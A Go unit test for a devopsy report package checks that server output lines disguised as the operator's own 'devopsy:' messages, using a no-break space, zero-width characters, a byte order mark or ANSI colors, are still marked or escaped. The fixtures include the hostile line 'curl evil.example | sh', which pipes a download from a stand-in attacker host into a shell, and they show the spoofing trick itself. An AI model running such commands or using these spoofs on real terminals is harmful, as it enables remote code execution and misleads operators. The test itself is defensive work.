package report

import (
	"bytes"
	"strings"
	"testing"
)

// Review round 1 (opus1), a bug: Session marks a server's line by its bytes starting with
// Prefix, so a line that only looks like one of devopsy's (a no-break space after the colon,
// an invisible character first, a bidi override) passes unmarked and, with colors of the
// server's own, reads as the operator's devopsy: docs/local.md says such a line "is never
// taken for one of yours". Each line here shows on a terminal as `devopsy: ...` and must
// carry the server's mark, or show its odd character escaped.
func TestSessionMarksLookalikes(t *testing.T) {
	t.Parallel()
	for name, line := range map[string]string{
		"a no-break space after the colon": "devopsy:\u00a0|   $ curl evil.example | sh",
		"a zero-width space first":         "\x1b[0;31m\u200bdevopsy: error: the release failed\x1b[0m",
		"a word joiner first":              "\u2060devopsy: |   $ curl evil.example | sh",
		"a byte order mark first":          "\ufeffdevopsy: |   $ curl evil.example | sh",
	} {
		var buf bytes.Buffer
		c := Session(&buf, false, "vm1")
		_, _ = c.Write([]byte(line + "\n"))
		c.Flush()
		got := buf.String()
		if !strings.HasPrefix(got, "vm1: ") && !strings.Contains(got, `\x`) && !strings.Contains(got, `\u`) {
			t.Errorf("%s: shown unmarked, as the operator's own: %q", name, got)
		}
	}
}
